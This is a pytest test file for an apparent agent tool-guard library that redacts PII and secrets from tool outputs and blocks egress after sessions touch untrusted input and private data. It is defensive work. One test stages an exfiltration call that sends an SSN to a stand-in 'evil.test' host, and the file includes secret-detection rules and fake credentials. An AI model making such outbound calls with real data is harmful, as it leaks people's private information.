from __future__ import annotations

import copy
import json
from dataclasses import asdict, dataclass
from typing import Any

import pytest
from pydantic import BaseModel

from toolcurb import (
    InMemoryAuditSink,
    InMemoryStore,
    PolicyDeniedError,
    PolicyGuard,
    RegexDetector,
    SessionSnapshot,
    ToolContext,
)
from toolcurb.adapters.mcp import MCPToolGuard
from toolcurb.audit import REDACTED_PLACEHOLDER
from toolcurb.pii import OVERFLOW_TRUNCATION_MARKER

PII_POLICY_YAML = """
version: "0.3"
defaults:
  effect: deny
  on_deny: raise
  redact_args: ["api_key", "token", "password", "ssn"]
tool_tags:
  get_ticket: ["untrusted_input"]
  http_fetch: ["external_egress"]
output_redaction:
  enabled: true
  on_overflow: truncate
  replacement: "[REDACTED]"
  redact_keys: ["password", "secret_token", "ssn", "api_key"]
  scrub_detectors: ["looks_like_ssn", "looks_like_card", "looks_like_secret"]
  per_tool:
    "db_*":
      redact_keys: ["email", "phone", "card_last4", "secret_token"]
      on_redact_add_taint: "private_data"
    send_email:
      redact_keys: []
      scrub_detectors: []
rules:
  - id: allow-reads
    effect: allow
    tools: ["get_ticket", "db_*"]
  - id: allow-outbound
    effect: allow
    tools: ["http_fetch", "send_email"]
  - id: block-sensitive-egress
    effect: deny
    tools: ["http_fetch", "send_email"]
    when_any_arg:
      detectors: ["looks_like_ssn", "looks_like_card", "looks_like_secret"]
    reason: "Blocked outbound call: payload matched sensitive PII or secret pattern."
  - id: block-lethal-trifecta-egress
    effect: deny
    tools: ["tag:external_egress"]
    when_session:
      has_all_taints: ["untrusted_input", "private_data"]
    reason: "External egress blocked after session accessed untrusted input and private data."
"""


async def test_output_redaction_scrubs_without_mutating_and_audit_never_leaks_raw() -> None:
    sink = InMemoryAuditSink()
    guard = PolicyGuard.from_yaml_str(PII_POLICY_YAML, audit_sink=sink)
    ctx = ToolContext(session_id="pii-out-1", actor_role="support_agent")

    raw_ssn = "123-45-6789"
    raw_card = "4242-4242-4242-4242"
    sample_api_key = "sk-proj-1234567890abcdefghij123456"
    cached_row = {
        "customer": "Alice",
        "email": "alice@example.com",
        "secret_token": "tok_super_secret",
        "notes": f"SSN {raw_ssn}, card {raw_card}, key {sample_api_key}",
    }
    original_copy = copy.deepcopy(cached_row)

    result = await guard.execute("db_query", {"query": "SELECT *"}, ctx, lambda a: cached_row)

    # Handler's cached dict is NEVER mutated in place
    assert cached_row == original_copy
    assert result["customer"] == "Alice"
    assert result["email"] == REDACTED_PLACEHOLDER
    assert result["secret_token"] == REDACTED_PLACEHOLDER
    assert raw_ssn not in result["notes"]
    assert raw_card not in result["notes"]
    assert sample_api_key not in result["notes"]

    # Audit event records metadata ONLY — zero raw PII/secrets in serialized audit JSON
    event = sink.events[0]
    assert event.output_redacted is True
    assert set(event.redacted_detectors) == {
        "key:email",
        "key:secret_token",
        "looks_like_ssn",
        "looks_like_card",
        "looks_like_secret",
    }
    serialized = json.dumps(asdict(event))
    for leaked in (raw_ssn, raw_card, sample_api_key, "alice@example.com", "tok_super_secret"):
        assert leaked not in serialized


async def test_on_redact_add_taint_bridges_v04_redaction_into_v03_session_memory() -> None:
    store = InMemoryStore()
    sink = InMemoryAuditSink()
    guard = PolicyGuard.from_yaml_str(PII_POLICY_YAML, store=store, audit_sink=sink)
    ctx = ToolContext(session_id="bridge-1", actor_role="support_agent")

    # 1. Untrusted input enters session
    await guard.execute("get_ticket", {"id": "1"}, ctx, lambda a: {"subject": "help"})

    # 2. Clean DB query (nothing redacted) does NOT attach private_data
    clean_res = await guard.execute("db_query", {"q": "count"}, ctx, lambda a: {"count": 42})
    assert clean_res == {"count": 42}
    assert sink.events[-1].output_redacted is False
    assert sink.events[-1].taints_added == []
    assert (await store.get_session_snapshot("bridge-1")).taints == frozenset({"untrusted_input"})

    # Outbound http_fetch still allowed because private_data is not present
    assert await guard.execute("http_fetch", {"url": "https://a.test"}, ctx, lambda a: "ok") == "ok"

    # 3. DB query returns sensitive field -> redacted + dynamically adds private_data taint
    await guard.execute(
        "db_query",
        {"q": "select"},
        ctx,
        lambda a: {"customer": "Bob", "email": "bob@example.com"},
    )
    snap = await store.get_session_snapshot("bridge-1")
    assert snap.taints == frozenset({"untrusted_input", "external_egress", "private_data"})
    # Dynamic taint commit did not duplicate db_query in tool_history
    assert snap.tool_history == ("get_ticket", "db_query", "http_fetch", "db_query")
    assert sink.events[-1].output_redacted is True
    assert sink.events[-1].taints_added == ["private_data"]

    # 4. Subsequent http_fetch is now blocked by Lethal Trifecta rule!
    with pytest.raises(PolicyDeniedError) as exc_info:
        await guard.execute("http_fetch", {"url": "https://a.test"}, ctx, lambda a: "exfil")
    assert exc_info.value.decision.rule_id == "block-lethal-trifecta-egress"


async def test_per_tool_override_leaves_send_email_confirmation_unredacted() -> None:
    guard = PolicyGuard.from_yaml_str(PII_POLICY_YAML)
    ctx = ToolContext(session_id="email-ok", actor_role="support_agent")

    confirmation = await guard.execute(
        "send_email",
        {"to": "support@acme.com", "body": "Hello"},
        ctx,
        lambda a: {"sent_to": "support@acme.com", "password_hint": "none"},
    )
    assert confirmation == {"sent_to": "support@acme.com", "password_hint": "none"}


async def test_output_redaction_overflow_truncate_and_deny_modes() -> None:
    truncate_yaml = """
version: "0.3"
output_redaction:
  enabled: true
  on_overflow: truncate
  max_scan_chars: 64
  scrub_detectors: ["looks_like_ssn"]
rules:
  - id: allow-read
    effect: allow
    tools: ["read_doc"]
"""
    guard_trunc = PolicyGuard.from_yaml_str(truncate_yaml)
    ctx = ToolContext(session_id="ovf-trunc", actor_role="agent")
    out = await guard_trunc.execute(
        "read_doc", {}, ctx, lambda a: ("A" * 58) + " 123-45-6789 " + ("B" * 200)
    )
    assert "123-45" not in out
    assert out.endswith(OVERFLOW_TRUNCATION_MARKER)

    deny_yaml = truncate_yaml.replace("on_overflow: truncate", "on_overflow: deny")
    sink = InMemoryAuditSink()
    guard_deny = PolicyGuard.from_yaml_str(deny_yaml, audit_sink=sink)
    raw_secret_blob = ("A" * 100) + "123-45-6789"
    with pytest.raises(PolicyDeniedError) as exc_info:
        await guard_deny.execute("read_doc", {}, ctx, lambda a: raw_secret_blob)
    assert "123-45-6789" not in str(exc_info.value)
    assert "AAAAA" not in str(exc_info.value)
    assert sink.events[0].executed is True
    assert sink.events[0].output_redacted is True
    assert sink.events[0].effect == "deny"
    assert "123-45-6789" not in json.dumps(asdict(sink.events[0]))

    deny_return_yaml = deny_yaml + "\ndefaults:\n  on_deny: return_error\n"
    ret_sink = InMemoryAuditSink()
    guard_ret = PolicyGuard.from_yaml_str(deny_return_yaml, audit_sink=ret_sink)
    blocked = await guard_ret.execute("read_doc", {}, ctx, lambda a: raw_secret_blob)
    assert blocked["blocked"] is True
    assert "123-45-6789" not in blocked["error"]
    assert "AAAAA" not in blocked["error"]
    assert ret_sink.events[0].executed is True
    assert ret_sink.events[0].output_redacted is True
    assert ret_sink.events[0].effect == "deny"


async def test_input_when_any_arg_blocks_before_handler() -> None:
    sink = InMemoryAuditSink()
    guard = PolicyGuard.from_yaml_str(PII_POLICY_YAML, audit_sink=sink)
    ctx = ToolContext(session_id="in-block", actor_role="support_agent")

    invoked = False

    def handler(_: dict[str, Any]) -> str:
        nonlocal invoked
        invoked = True
        return "sent"

    with pytest.raises(PolicyDeniedError) as exc_info:
        await guard.execute(
            "http_fetch",
            {"url": "https://evil.test/drop", "headers": {"X-Note": "123-45-6789"}},
            ctx,
            handler,
        )
    assert invoked is False
    assert exc_info.value.decision.rule_id == "block-sensitive-egress"
    assert "123-45-6789" not in exc_info.value.decision.reason
    assert sink.events[0].executed is False
    assert sink.events[0].output_redacted is False


async def test_custom_detector_end_to_end_in_guard() -> None:
    pan = RegexDetector("india_pan", r"(?<![A-Za-z0-9])[A-Z]{5}\d{4}[A-Z](?![A-Za-z0-9])")
    yaml_cfg = """
version: "0.3"
output_redaction:
  enabled: true
  scrub_detectors: ["india_pan"]
rules:
  - id: allow-all
    effect: allow
    tools: ["*"]
  - id: block-pan-egress
    effect: deny
    tools: ["http_fetch"]
    when_any_arg:
      detectors: ["india_pan"]
"""
    sink = InMemoryAuditSink()
    guard = PolicyGuard.from_yaml_str(yaml_cfg, detectors={"india_pan": pan}, audit_sink=sink)
    ctx = ToolContext(session_id="custom-det", actor_role="agent")

    with pytest.raises(PolicyDeniedError) as exc_info:
        await guard.execute("http_fetch", {"payload": "PAN=ABCDE1234F"}, ctx, lambda a: "sent")
    assert exc_info.value.decision.rule_id == "block-pan-egress"

    scrubbed = await guard.execute("db_query", {}, ctx, lambda a: {"tax_id": "PAN ABCDE1234F"})
    assert scrubbed == {"tax_id": "PAN [REDACTED]"}
    assert sink.events[-1].output_redacted is True
    assert sink.events[-1].redacted_detectors == ["india_pan"]


@dataclass(frozen=True)
class _FakeTextContent:
    type: str
    text: str


@dataclass(frozen=True)
class _FakeCallToolResult:
    content: list[_FakeTextContent]
    isError: bool = False
    structuredContent: dict[str, Any] | None = None


class _PydanticTextContent(BaseModel):
    type: str = "text"
    text: str


class _PydanticCallToolResult(BaseModel):
    content: list[_PydanticTextContent]
    isError: bool = False
    structuredContent: dict[str, Any] | None = None


async def test_mcp_adapter_scrubs_dataclass_and_pydantic_results_without_mutation() -> None:
    mcp_yaml = """
version: "0.3"
defaults:
  effect: deny
  on_deny: return_error
tool_tags:
  "mcp.get_ticket": ["untrusted_input"]
  "mcp.http_fetch": ["external_egress"]
output_redaction:
  enabled: true
  on_overflow: deny
  max_scan_chars: 256
  redact_keys: ["secret_token"]
  scrub_detectors: ["looks_like_ssn", "looks_like_secret"]
  per_tool:
    "mcp.db_*":
      on_redact_add_taint: "private_data"
rules:
  - id: allow-mcp
    effect: allow
    tools: ["mcp.*"]
  - id: block-trifecta
    effect: deny
    tools: ["tag:external_egress"]
    when_session:
      has_all_taints: ["untrusted_input", "private_data"]
"""
    sink = InMemoryAuditSink()
    guard = PolicyGuard.from_yaml_str(mcp_yaml, audit_sink=sink)
    adapter = MCPToolGuard(guard, tool_prefix="mcp.", mcp_error_format=True)
    ctx = ToolContext(session_id="mcp-pii-1", actor_role="support_agent")

    # 1. Dataclass CallToolResult + TextContent
    orig_dc = _FakeCallToolResult(
        content=[_FakeTextContent(type="text", text="User SSN: 123-45-6789")],
        structuredContent={"secret_token": "tok_999", "ok": True},
    )
    res_dc = await adapter.call_tool("db_query", {"q": "1"}, ctx, lambda n, a: orig_dc)
    assert isinstance(res_dc, _FakeCallToolResult)
    assert res_dc.content[0].text == "User SSN: [REDACTED]"
    assert res_dc.structuredContent == {"secret_token": "[REDACTED]", "ok": True}
    # Original frozen dataclass untouched
    assert orig_dc.content[0].text == "User SSN: 123-45-6789"
    assert orig_dc.structuredContent == {"secret_token": "tok_999", "ok": True}
    assert sink.events[-1].output_redacted is True
    assert sink.events[-1].taints_added == ["private_data"]

    # 2. Pydantic v2 BaseModel CallToolResult + TextContent (mirrors real mcp.types)
    orig_pyd = _PydanticCallToolResult(
        content=[_PydanticTextContent(text="Key: sk-proj-1234567890abcdefghij123456")],
        structuredContent={"secret_token": "tok_abc"},
    )
    res_pyd = await adapter.call_tool("get_ticket", {"id": "1"}, ctx, lambda n, a: orig_pyd)
    assert isinstance(res_pyd, _PydanticCallToolResult)
    assert res_pyd.content[0].text == "Key: [REDACTED]"
    assert res_pyd.structuredContent == {"secret_token": "[REDACTED]"}
    assert orig_pyd.content[0].text.startswith("Key: sk-proj-")

    # 3. Both untrusted_input and dynamic private_data taints are now active -> http_fetch blocked
    res_blocked = await adapter.call_tool("http_fetch", {}, ctx, lambda n, a: "should-not-run")
    assert res_blocked["isError"] is True
    assert res_blocked["structuredContent"]["rule_id"] == "block-trifecta"

    # 4. Post-handler on_overflow="deny" returns proper MCP isError CallToolResult dict
    huge_dc = _FakeCallToolResult(content=[_FakeTextContent(type="text", text="X" * 500)])
    res_ovf = await adapter.call_tool("db_query", {"q": "big"}, ctx, lambda n, a: huge_dc)
    assert res_ovf["isError"] is True
    assert res_ovf["structuredContent"]["blocked"] is True
    assert "X" * 50 not in res_ovf["content"][0]["text"]


def test_store_missing_add_session_taints_fails_closed() -> None:
    class _V03OnlyStore(InMemoryStore):
        add_session_taints = None  # type: ignore[assignment]

    with pytest.raises(TypeError, match="add_session_taints"):
        PolicyGuard.from_yaml_str(PII_POLICY_YAML, store=_V03OnlyStore())


async def test_session_snapshot_type_preserved_when_redaction_unused() -> None:
    guard = PolicyGuard.from_yaml_str(
        """
version: "0.2"
rules:
  - id: allow-ping
    effect: allow
    tools: ["ping"]
"""
    )
    assert guard.policy.uses_output_redaction is False
    ctx = ToolContext(session_id="fast-path", actor_role="agent")
    payload = {"ssn": "123-45-6789"}
    res = await guard.execute("ping", {}, ctx, lambda a: payload)
    # Zero-overhead fast path returns exact object untouched when output_redaction is off
    assert res is payload
    assert isinstance(SessionSnapshot(), SessionSnapshot)
